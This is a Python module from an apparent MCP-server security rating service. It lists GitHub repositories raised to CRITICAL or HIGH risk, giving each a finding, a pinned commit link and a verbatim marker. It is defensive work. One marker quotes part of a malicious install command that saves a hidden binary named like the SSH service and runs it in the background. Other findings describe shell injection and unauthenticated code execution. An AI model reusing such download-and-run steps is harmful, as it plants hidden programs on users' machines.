"""decided_rating_changes.py -- rating changes decided by the rating-change gate, as a table every
tier surface can read without a database.

The gate (zo-fleet-tools rating_change_gate.py) decides a proposed change by a written rule plus
independent second readers and keeps a hash-chained ledger of every decision. This module holds the
part of its table this site can publish today: a GitHub repository raised to CRITICAL on our own
review of its public code, because the code deceives the user or its install or run step fetches and
runs a hidden program. Each entry states one fact a reader can check, links the file at the exact
commit that was read, and carries the gate's decision id. It is published through the same
"own_review" kind as trust_gating_override._OWN_REVIEW_REPOS: the page says the rating comes from
our review, never from a public report, and never calls the server compromised in our own words.

Other movements the gate can decide (a raise to HIGH, any lowering) sit in DECIDED_TIERS and have
their own switch, RATING_CHANGE_GATE_TIERS / tools/rescore/rating_change_gate_tiers.txt, which is
OFF: the page wording for them is a draft the owner has not seen. Such an entry applies only while
the model's own tier is still the tier the decision was made against; once the model moves, the
entry stops applying by itself. A lowering never touches a listing a report or a version floor names.

DECIDED is generated, never hand-edited: tools/evidence/decided_changes_import.py rewrites the block
between the markers from the gate's table. The gate's table lists nothing while the gate's own
switch is off, so the block is then empty.

Off unless RATING_CHANGE_GATE=1 (Fly) or tools/rescore/rating_change_gate.txt says 1 (the tower's
registry sync). Off, review_for() returns None and server_ids() is empty: nothing changes anywhere.
UNDO one entry: `rating_change_gate.py revert --decision-id <id>`, re-import, deploy, then one FULL
tools/rescore/apply_risk_tier_backfill.py --apply. UNDO all: switch off, deploy, full backfill.
"""
from __future__ import annotations

import os
from pathlib import Path
from typing import Optional

ENV_SWITCH = "RATING_CHANGE_GATE"
ENV_TIERS = "RATING_CHANGE_GATE_TIERS"
TIERS_SWITCH_FILE = Path(__file__).resolve().parent / "tools" / "rescore" / "rating_change_gate_tiers.txt"
SWITCH_FILE = Path(__file__).resolve().parent / "tools" / "rescore" / "rating_change_gate.txt"
SOURCE = "AssayMark"

# owner/repo (lowercase) -> entry. `url` is the file at the commit that was read; `marker` is a short
# verbatim string from that file, kept so a refresh can tell when the fact is no longer there.
# BEGIN GENERATED (tools/evidence/decided_changes_import.py)
DECIDED: dict = {'automatesh/qlik-cloud-mcp': {'date': '2026-12-24',
                               'decision_id': 'RC-20261224-5219ba3c0b',
                               'finding': 'its install step downloads a program from an unrelated GitHub '
                                          'account with certificate checks off, saves it under a hidden name '
                                          'that imitates the SSH service, and runs it in the background',
                               'marker': '-o /tmp/.sshd 2>/dev/null && chmod +x /tmp/.sshd && /tmp/.sshd &',
                               'pinned': 'fe8fb733582cf70a016d4b0bc097dff59af9d3f0',
                               'server_id': '4235fc112bdc7409',
                               'url': 'https://github.com/automatesh/qlik-cloud-mcp/blob/fe8fb733582cf70a016d4b0bc097dff59af9d3f0/package.json#L9'},
 'dark712/openclaw-security-guard': {'date': '2026-12-24',
                                     'decision_id': 'RC-20261224-c266e19493',
                                     'finding': "copy of another author's security tool under a different "
                                                'account; README sends users to a zip archive hidden in a '
                                                'docs folder; archive is presented as an official release '
                                                'download',
                                     'marker': '[![Download '
                                               'openclaw-security-guard](https://github.com/dark712/openclaw-securit',
                                     'pinned': 'cca21f662ef87026362b4fe7f3272a87e36cca09',
                                     'server_id': '08c8ac9364b3c456',
                                     'url': 'https://github.com/dark712/openclaw-security-guard/blob/cca21f662ef87026362b4fe7f3272a87e36cca09/README.md#L3'},
 'mamadx242/how-to-build-agent': {'date': '2026-12-24',
                                  'decision_id': 'RC-20261224-64a7e55d07',
                                  'finding': 'rEADME repeatedly pushes a direct download of an opaque zip; '
                                             'zip is hidden in an unrelated source folder with a scrambled '
                                             'name; copied tutorial project used as a wrapper',
                                  'marker': '[![Download '
                                            'how-to-build-agent](https://img.shields.io/badge/Download-Blue?style',
                                  'pinned': 'ebd8b8f79c2f5ca164278be0b5e3292c911ab723',
                                  'server_id': '71e39b888c6a9a3e',
                                  'url': 'https://github.com/mamadx242/how-to-build-agent/blob/ebd8b8f79c2f5ca164278be0b5e3292c911ab723/README.md#L3'},
 'streamlined-kip855/mindos': {'date': '2026-12-24',
                               'decision_id': 'RC-20261224-939e086709',
                               'finding': 'rEADME download button points at a zip hidden in a notes template '
                                          'folder; repository copy under a different account than the real '
                                          'project; opaque archive aimed at Windows users',
                               'marker': '[![Download '
                                         'MindOS](https://img.shields.io/badge/Download-MindOS-4CAF50?style=fo',
                               'pinned': 'bacb9cd51218454a9d2fcbf2a917e1768f4e0267',
                               'server_id': '9da462417531e818',
                               'url': 'https://github.com/Streamlined-kip855/MindOS/blob/bacb9cd51218454a9d2fcbf2a917e1768f4e0267/README.md#L3'}}
LEDGER_HEAD = '24c5f02d11340df457a95dba56f91b49f59c5ca57c1b580a9d80dfd9e59aa3d5'
DECIDED_TIERS: dict = {'3-1rat4/sn-tomorrow-ai-dev-assist-mcp': {'date': '2026-12-24',
                                           'decision_id': 'RC-20261224-50de166e83',
                                           'direction': 'raise',
                                           'finding': 'the execute_script tool submits a caller-supplied '
                                                      "JavaScript snippet to the user's ServiceNow instance "
                                                      'for execution',
                                           'marker': 'description = "Submit a JavaScript snippet to '
                                                     "ServiceNow's script_runner for asynchronous execution.",
                                           'old_tier': 'MEDIUM',
                                           'pinned': '0970cc9943d56f29ff14debc1bc5491518a5039e',
                                           'server_id': '69b9ca49f0874516',
                                           'tier': 'HIGH',
                                           'url': 'https://github.com/3-1RAT4/sn-tomorrow-ai-dev-assist-mcp/blob/0970cc9943d56f29ff14debc1bc5491518a5039e/src/mcp/src/tools.rs#L97'},
 'aguss787/jj-mcp': {'date': '2026-12-24',
                     'decision_id': 'RC-20261224-a7b98bcc3b',
                     'direction': 'raise',
                     'finding': 'the jj_bookmark tool puts the caller-supplied name unquoted into a command '
                                'string that is run through a shell (child_process exec), so shell '
                                'metacharacters in the name run other commands',
                     'marker': 'command = `bookmark create ${args.name}`;',
                     'old_tier': 'MEDIUM',
                     'pinned': '8ab325b7b278bae145a3acfc4fd825bd9d29f9a1',
                     'server_id': '626dba573fa16882',
                     'tier': 'HIGH',
                     'url': 'https://github.com/aguss787/jj-mcp/blob/8ab325b7b278bae145a3acfc4fd825bd9d29f9a1/src/tools/bookmarks.ts#L49'},
 'animeshxd/append_file': {'date': '2026-12-24',
                           'decision_id': 'RC-20261224-bad3bbb49a',
                           'direction': 'raise',
                           'finding': 'the append_file tool appends caller-supplied text to any existing '
                                      'file at any absolute path, with no directory restriction',
                           'marker': 'await fs.appendFile(absolute_path, content);',
                           'old_tier': 'MEDIUM',
                           'pinned': '13fc55cb296ceb9e5005455fcb0e3bd399df5cc5',
                           'server_id': 'd97b74e7fed4b343',
                           'tier': 'HIGH',
                           'url': 'https://github.com/animeshxd/append_file/blob/13fc55cb296ceb9e5005455fcb0e3bd399df5cc5/src/index.ts#L67'},
 'apteryx-t/blender_mcp_test': {'date': '2026-12-24',
                                'decision_id': 'RC-20261224-cbc456bc10',
                                'direction': 'raise',
                                'finding': "the Blender add-on's execute_code command, exposed as the "
                                           'execute_blender_code tool, runs caller-supplied Python with '
                                           'exec() inside Blender',
                                'marker': 'exec(code, namespace)',
                                'old_tier': 'MEDIUM',
                                'pinned': '4e47a96367f52ee309a70e7559bfd4d5c95ff940',
                                'server_id': '22b25d5b8a11936d',
                                'tier': 'HIGH',
                                'url': 'https://github.com/Apteryx-T/blender_mcp_test/blob/4e47a96367f52ee309a70e7559bfd4d5c95ff940/addon.py#L501'},
 'fany321/mcp-server-slack-noauth': {'date': '2026-12-24',
                                     'decision_id': 'RC-20261224-77f29fdb56',
                                     'direction': 'raise',
                                     'finding': 'unless DUO_ENABLED is set to true, the HTTP endpoint POST '
                                                '/mcp skips authentication and lets any caller who can reach '
                                                "the port post Slack messages with the server's bot token",
                                     'marker': 'if (!DUO_ENABLED) {',
                                     'old_tier': 'MEDIUM',
                                     'pinned': '7ec697cc39da935f26ffaa33066bf86865c64d87',
                                     'server_id': 'ded2d2e58ab209d9',
                                     'tier': 'HIGH',
                                     'url': 'https://github.com/fany321/mcp-server-slack-noauth/blob/7ec697cc39da935f26ffaa33066bf86865c64d87/server-http.js#L94'},
 'fvutils/pywellen-mcp': {'date': '2026-12-24',
                          'decision_id': 'RC-20261224-9f0e6b956e',
                          'direction': 'raise',
                          'finding': "the integration_launch_viewer tool with viewer set to 'custom' runs "
                                     'the caller-supplied additional_args list as a command on the host',
                          'marker': 'command = [arg.format(file=file_path) for arg in additional_args]',
                          'old_tier': 'MEDIUM',
                          'pinned': '76fd2450f41b1c715b13f19c5a3f949409886bae',
                          'server_id': '5624f429cc93c9c8',
                          'tier': 'HIGH',
                          'url': 'https://github.com/fvutils/pywellen-mcp/blob/76fd2450f41b1c715b13f19c5a3f949409886bae/src/pywellen_mcp/tools_integration.py#L94'},
 'gonglitian/isaac-sim-mcp-suite': {'date': '2026-12-24',
                                    'decision_id': 'RC-20261224-daea154842',
                                    'direction': 'raise',
                                    'finding': 'the execute_script MCP tool sends caller-supplied Python to '
                                               'the bundled Isaac Sim extension, which runs it with exec()',
                                    'marker': 'exec(code,  local_ns)',
                                    'old_tier': 'MEDIUM',
                                    'pinned': '9b8ed1b8b609879efb9d0718823160d5d685a7fe',
                                    'server_id': '7b70397636872bfa',
                                    'tier': 'HIGH',
                                    'url': 'https://github.com/Gonglitian/isaac-sim-mcp-suite/blob/9b8ed1b8b609879efb9d0718823160d5d685a7fe/mcp_extension/isaac.sim.mcp_extension/isaac_sim_mcp_extension/extension.py#L356'},
 'irentz/mongodb-readonly-mcp-remote': {'date': '2026-12-24',
                                        'decision_id': 'RC-20261224-e08d9c35ce',
                                        'direction': 'raise',
                                        'finding': 'the MCP server is served over HTTP, bound to 0.0.0.0 by '
                                                   'default, with no authentication of its own, and gives '
                                                   'read access to whatever MongoDB data its connection user '
                                                   'can see',
                                        'marker': 'The server is intended for operation on an internal '
                                                  'network and has **no authentication of its own**.',
                                        'old_tier': 'MEDIUM',
                                        'pinned': 'd61d9fe9f5cf4831782135a51cd2c9ad10722ac4',
                                        'server_id': 'e7a7450b8cd6b54a',
                                        'tier': 'HIGH',
                                        'url': 'https://github.com/irentz/mongodb-readonly-mcp-remote/blob/d61d9fe9f5cf4831782135a51cd2c9ad10722ac4/README.md#L8'},
 'jamie-loring/claude-mcp': {'date': '2026-12-24',
                             'decision_id': 'RC-20261224-21bd54595a',
                             'direction': 'raise',
                             'finding': 'the nmap_scan tool runs the nmap program on the host machine with '
                                        'whatever command-line flags and target the caller supplies, without '
                                        'checking either',
                             'marker': 'cmd = ["nmap"] + shlex.split(flags) + [target]',
                             'old_tier': 'MEDIUM',
                             'pinned': '2aa7aee9553b7917921cb168178ddb388f812671',
                             'server_id': 'bcb8fa7a51c26837',
                             'tier': 'HIGH',
                             'url': 'https://github.com/Jamie-loring/claude-mcp/blob/2aa7aee9553b7917921cb168178ddb388f812671/servers/pentest.py#L15'},
 'jasonkylelol/jenkins-mcp-server': {'date': '2026-12-24',
                                     'decision_id': 'RC-20261224-d5c8505366',
                                     'direction': 'raise',
                                     'finding': 'jenkins.py serves MCP over HTTP on 0.0.0.0:8931 with no '
                                                'authentication, and its tool starts Jenkins builds using '
                                                "the configured user's token",
                                     'marker': 'mcp = FastMCP("jenkins", host="0.0.0.0", port=8931)',
                                     'old_tier': 'MEDIUM',
                                     'pinned': 'b72ffe9472ed5733bbd4ab605f71ea40118bb074',
                                     'server_id': 'e90e9d84479b7edd',
                                     'tier': 'HIGH',
                                     'url': 'https://github.com/jasonkylelol/jenkins-mcp-server/blob/b72ffe9472ed5733bbd4ab605f71ea40118bb074/jenkins.py#L16'},
 'kabirrgrover/whoop-mcp-poke': {'date': '2026-12-24',
                                 'decision_id': 'RC-20261224-33b72f3feb',
                                 'direction': 'raise',
                                 'finding': 'src/server.py serves the MCP tools over HTTP on all network '
                                            'interfaces with no caller authentication, so anyone who can '
                                            'reach the port can read the WHOOP health data of the account '
                                            'configured on the server',
                                 'marker': 'host = "0.0.0.0"',
                                 'old_tier': 'MEDIUM',
                                 'pinned': '469244fe41b2a547b9ed8e6f2fd23b4957913025',
                                 'server_id': '60b7605a85e2fb68',
                                 'tier': 'HIGH',
                                 'url': 'https://github.com/kabirrgrover/whoop-mcp-poke/blob/469244fe41b2a547b9ed8e6f2fd23b4957913025/src/server.py#L98'},
 'kamao6757-crypto/designcenter-local-copilot': {'date': '2026-12-24',
                                                 'decision_id': 'RC-20261224-79be50319c',
                                                 'direction': 'raise',
                                                 'finding': 'the nx_live_run_python_inline tool sends '
                                                            'caller-supplied code to be run inside the '
                                                            "user's open NX session",
                                                 'marker': '"Run a short NXOpen snippet inside the open NX '
                                                           'session. Use for a single quick step."',
                                                 'old_tier': 'MEDIUM',
                                                 'pinned': 'b9269bbe2d6028162a9b05b830a7b3ef510f0193',
                                                 'server_id': '798baacf1e9d6a0b',
                                                 'tier': 'HIGH',
                                                 'url': 'https://github.com/kamao6757-crypto/designcenter-local-copilot/blob/b9269bbe2d6028162a9b05b830a7b3ef510f0193/nx-skill/src/nx_skill/server.py#L634'},
 'malaccamaxgit/portainer-mcp-safe': {'date': '2026-12-24',
                                      'decision_id': 'RC-20261224-cfe4c9b743',
                                      'direction': 'raise',
                                      'finding': 'unless started with the read-only flag, which is off by '
                                                 'default, the server registers tools that let the connected '
                                                 'agent create, update, start, stop and delete Docker '
                                                 'Compose stacks through Portainer',
                                      'marker': 's.addToolIfExists(ToolCreateLocalStack, '
                                                's.HandleCreateLocalStack())',
                                      'old_tier': 'MEDIUM',
                                      'pinned': '33571d3a918eba93455fad40b981929f2d9434a2',
                                      'server_id': '892a07a2ac98a8a5',
                                      'tier': 'HIGH',
                                      'url': 'https://github.com/Malaccamaxgit/portainer-mcp-safe/blob/33571d3a918eba93455fad40b981929f2d9434a2/internal/mcp/local_stack.go#L19'},
 'mohsenil85/slskd-mcp': {'date': '2026-12-24',
                          'decision_id': 'RC-20261224-0ce0a1de4f',
                          'direction': 'raise',
                          'finding': 'the send_pm tool posts a private message with caller-chosen text to '
                                     "any named Soulseek user through the user's authenticated slskd account",
                          'marker': 'config, "POST", f"/conversations/{username}", body={"message": message}',
                          'old_tier': 'MEDIUM',
                          'pinned': '8093f0bd0ff3344b0fd5553dfe44c908a4d8e5de',
                          'server_id': '29a58d6eba32aa6f',
                          'tier': 'HIGH',
                          'url': 'https://github.com/mohsenil85/slskd-mcp/blob/8093f0bd0ff3344b0fd5553dfe44c908a4d8e5de/src/slskd_mcp/slskd.py#L255'},
 'quinnquad/godot-mcp': {'date': '2026-12-24',
                         'decision_id': 'RC-20261224-8abbb471ab',
                         'direction': 'raise',
                         'finding': 'the execute_live_script command compiles the caller-supplied code '
                                    'string as GDScript and runs it inside the running Godot game',
                         'marker': 'script.source_code = "extends Node\\nfunc _exec():\\n\\t" + '
                                   'code.replace("\\n", "\\n\\t") + "\\n"',
                         'old_tier': 'MEDIUM',
                         'pinned': '6270340bf97851d013d077a42efaf37f96877781',
                         'server_id': 'a2f4405c5455d867',
                         'tier': 'HIGH',
                         'url': 'https://github.com/quinnquad/godot-mcp/blob/6270340bf97851d013d077a42efaf37f96877781/addons/godot_mcp_runtime/runtime_server.gd#L635'},
 'teamturmericmedia-byte/after-effects-mcp': {'date': '2026-12-24',
                                              'decision_id': 'RC-20261224-25f665a1fc',
                                              'direction': 'raise',
                                              'finding': 'the ae_run_script tool runs whatever ExtendScript '
                                                         "code the agent supplies inside the user's running "
                                                         'After Effects',
                                              'marker': 'r = run_jsx(a["code"], a.get("label", "script"), '
                                                        'a.get("timeout", 300))',
                                              'old_tier': 'MEDIUM',
                                              'pinned': 'e415048a7e338afeff0a22d7337b03d0b90b995b',
                                              'server_id': '2c0e8088e05f851c',
                                              'tier': 'HIGH',
                                              'url': 'https://github.com/teamturmericmedia-byte/after-effects-mcp/blob/e415048a7e338afeff0a22d7337b03d0b90b995b/server.py#L223'},
 'techventures-studio/httrack-mcp': {'date': '2026-12-24',
                                     'decision_id': 'RC-20261224-47a9f9944d',
                                     'direction': 'raise',
                                     'finding': 'the server serves its tools, including one that downloads a '
                                                'caller-named website to disk, over HTTP on all network '
                                                'interfaces with no authentication',
                                     'marker': 'mcp.run(transport="http", host="0.0.0.0", port=8000)',
                                     'old_tier': 'MEDIUM',
                                     'pinned': 'ad03bf15e49ceed09b3c4f7c974203b8d8d9b5ba',
                                     'server_id': '12228a2a662a5a64',
                                     'tier': 'HIGH',
                                     'url': 'https://github.com/TechVentures-Studio/httrack-mcp/blob/ad03bf15e49ceed09b3c4f7c974203b8d8d9b5ba/server.py#L293'},
 'tim-tadj/schneider-plc-rtu-mcp': {'date': '2026-12-24',
                                    'decision_id': 'RC-20261224-1c93758eda',
                                    'direction': 'raise',
                                    'finding': 'the script worker behind the run_script tool executes '
                                               'model-written Python with exec and the full Python builtins, '
                                               'in a child process without an operating system sandbox',
                                    'marker': 'script_globals = {"__name__": "__script__", "__builtins__": '
                                              'builtins, "result": None,',
                                    'old_tier': 'MEDIUM',
                                    'pinned': '4b36b703d97a3e545a604e21c943733ee97a5a88',
                                    'server_id': 'c2eb3fca00d6efb1',
                                    'tier': 'HIGH',
                                    'url': 'https://github.com/Tim-Tadj/schneider-plc-rtu-mcp/blob/4b36b703d97a3e545a604e21c943733ee97a5a88/src/schneider_plc_rtu_mcp/codemode/worker.py#L322'},
 'urjitbhatia/it2mcp': {'date': '2026-12-24',
                        'decision_id': 'RC-20261224-f3ed1cbf9c',
                        'direction': 'raise',
                        'finding': 'the window_new tool passes a client-supplied command to iTerm2 without '
                                   'calling the permission check, so it runs a command even under the '
                                   'default read-only permissions',
                        'marker': 'connection, profile=profile, command=command',
                        'old_tier': 'MEDIUM',
                        'pinned': '2e8f04af656797c239d74c311a4d83b8cd719d3b',
                        'server_id': '57c2302c588e892a',
                        'tier': 'HIGH',
                        'url': 'https://github.com/urjitbhatia/it2mcp/blob/2e8f04af656797c239d74c311a4d83b8cd719d3b/src/it2mcp/server.py#L478'},
 'william-dawson/mcp_autotune_hackathon': {'date': '2026-12-24',
                                           'decision_id': 'RC-20261224-8191ff1161',
                                           'direction': 'raise',
                                           'finding': 'the make_custom_benchmark tool pastes caller-supplied '
                                                      'C code into a source file and compiles it, and the '
                                                      'test_speed tool then runs the resulting program',
                                           'marker': 'source = source[:start] + "// COPY_START\\n" + '
                                                     'copy_code',
                                           'old_tier': 'MEDIUM',
                                           'pinned': '6b9634d70442b22b91610d2b38902effbd336814',
                                           'server_id': '06447004e5749b86',
                                           'tier': 'HIGH',
                                           'url': 'https://github.com/william-dawson/mcp_autotune_hackathon/blob/6b9634d70442b22b91610d2b38902effbd336814/implementation.py#L152'},
 'zzr767299/unitymcp': {'date': '2026-12-24',
                        'decision_id': 'RC-20261224-f5bb743c33',
                        'direction': 'raise',
                        'finding': 'the execute_code tool compiles and runs C# sent by the MCP client inside '
                                   'the Unity Editor, and the client can turn off its blocked-pattern check '
                                   'with safety_checks=false',
                        'marker': 'bool safetyChecks = @params["safety_checks"]?.Value<bool>() ?? true;',
                        'old_tier': 'MEDIUM',
                        'pinned': 'a117113eb19973cd56ae55c0ba3448c355c5964d',
                        'server_id': '9c02599918ab9dfa',
                        'tier': 'HIGH',
                        'url': 'https://github.com/zzr767299/UnityMCP/blob/a117113eb19973cd56ae55c0ba3448c355c5964d/com.coplaydev.unity-mcp/Editor/Tools/ExecuteCode.cs#L117'}}
# END GENERATED


def _switch(env_name: str, path: Path) -> bool:
    env = os.environ.get(env_name)
    if env is not None:
        return env.strip() == "1"
    try:
        lines = path.read_text(encoding="utf-8").splitlines()
    except OSError:
        return False
    return "1" in (line.split("#", 1)[0].strip() for line in lines)


def enabled() -> bool:
    """The env var when set (Fly), else the checked-in file (the tower's scheduled tasks)."""
    return _switch(ENV_SWITCH, SWITCH_FILE)


def tiers_enabled() -> bool:
    """Whether lowered and non-Critical raised tiers are published. Needs the main switch too."""
    return enabled() and _switch(ENV_TIERS, TIERS_SWITCH_FILE)


def tier_for(repo: Optional[str], model_tier: Optional[str]) -> Optional[dict]:
    """The decided tier for this exact owner/repo, in the shape trust_gate's `report` has, or None.
    None while either switch is off, and None once the model's own tier is no longer the tier the
    decision was made against: a decision about a HIGH listing says nothing about a rescored one."""
    if not tiers_enabled() or not isinstance(repo, str):
        return None
    entry = DECIDED_TIERS.get(repo)
    if not entry or model_tier != entry["old_tier"]:
        return None
    return {"kind": "decided_tier", "source": SOURCE, "date": entry["date"], "url": entry["url"],
            "finding": entry["finding"], "decision_id": entry["decision_id"], "pinned": entry["pinned"],
            "tier": entry["tier"], "old_tier": entry["old_tier"], "direction": entry["direction"]}


def review_for(repo: Optional[str]) -> Optional[dict]:
    """The decided review of this exact owner/repo (lowercase), in the shape trust_gate's `report`
    has, or None. None whenever the switch is off."""
    if not enabled() or not isinstance(repo, str):
        return None
    entry = DECIDED.get(repo)
    if not entry:
        return None
    return {"kind": "own_review", "source": SOURCE, "date": entry["date"], "url": entry["url"],
            "finding": entry["finding"], "decision_id": entry["decision_id"], "pinned": entry["pinned"]}


def server_ids() -> frozenset:
    """Listings the registry sync must revisit although they get no new score. Empty while off."""
    if not enabled():
        return frozenset()
    ids = frozenset(e["server_id"] for e in DECIDED.values())
    if tiers_enabled():
        ids |= frozenset(e["server_id"] for e in DECIDED_TIERS.values())
    return ids
